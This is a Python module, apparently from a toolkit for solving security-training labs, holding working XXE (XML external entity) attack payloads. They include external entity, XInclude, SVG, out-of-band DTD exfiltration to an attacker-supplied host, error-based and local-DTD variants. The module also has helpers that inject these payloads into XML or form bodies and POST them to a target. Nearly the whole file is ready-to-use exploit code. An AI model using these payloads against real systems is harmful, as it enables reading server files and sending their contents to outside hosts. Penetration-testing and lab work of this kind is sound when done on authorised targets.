from __future__ import annotations

import re
from urllib.parse import quote

from ..client import Target

XML = "<stockCheck><productId>1</productId><storeId>1</storeId></stockCheck>"
FORM = "productId=1&storeId=1"
DECL = '<?xml version="1.0" encoding="UTF-8"?>'

ENTITY = '<!DOCTYPE test [ <!ENTITY xxe SYSTEM "{uri}"> ]>'
XINCLUDE = '<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="{uri}"/></foo>'
SVG = (
    '<?xml version="1.0" standalone="yes"?>'
    '<!DOCTYPE test [ <!ENTITY xxe SYSTEM "{uri}" > ]>'
    '<svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" version="1.1">'
    '<text font-size="16" x="0" y="16">&xxe;</text>'
    "</svg>"
)
DTD_OOB = (
    '<!ENTITY % file SYSTEM "{uri}">\n'
    "<!ENTITY % eval \"<!ENTITY &#x25; exfil SYSTEM '{oob}/?x=%file;'>\">\n"
    "%eval;\n"
    "%exfil;"
)
DTD_ERROR = (
    '<!ENTITY % file SYSTEM "{uri}">\n'
    "<!ENTITY % eval \"<!ENTITY &#x25; error SYSTEM 'file:///invalid/%file;'>\">\n"
    "%eval;\n"
    "%error;"
)
REMOTE = '<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "{dtd}"> %xxe;]>'
LOCAL = (
    "<!DOCTYPE foo [\n"
    '<!ENTITY % local_dtd SYSTEM "file://{dtd}">\n'
    "<!ENTITY % {entity} '\n"
    '<!ENTITY &#x25; file SYSTEM "{uri}">\n'
    "<!ENTITY &#x25; eval \"<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>\">\n"
    "&#x25;eval;\n"
    "&#x25;error;\n"
    "'>\n"
    "%local_dtd;\n"
    "]>"
)


def doctype(body: str, dt: str) -> str:
    if "?>" in body:
        head, _, tail = body.partition("?>")
        return f"{head}?>\n{dt}{tail}"
    return f"{DECL}\n{dt}\n{body}"


def set_tag(body: str, tag: str, value: str) -> str:
    return re.sub(rf"(<{tag}\b[^>]*>).*?(</{tag}>)", rf"\g<1>{value}\g<2>", body, count=1)


def set_field(form: str, field: str, value: str) -> str:
    return re.sub(rf"({field}=)[^&]*", lambda m: m.group(1) + quote(value, safe=""), form, count=1)


def send(url: str, path: str, body: str, *, session: str | None = None, form: bool = False) -> str:
    ct = "application/x-www-form-urlencoded" if form else "application/xml"
    with Target.from_url(url, session=session, http2=False) as t:
        return t.post(path, content=body, headers={"Content-Type": ct}).text
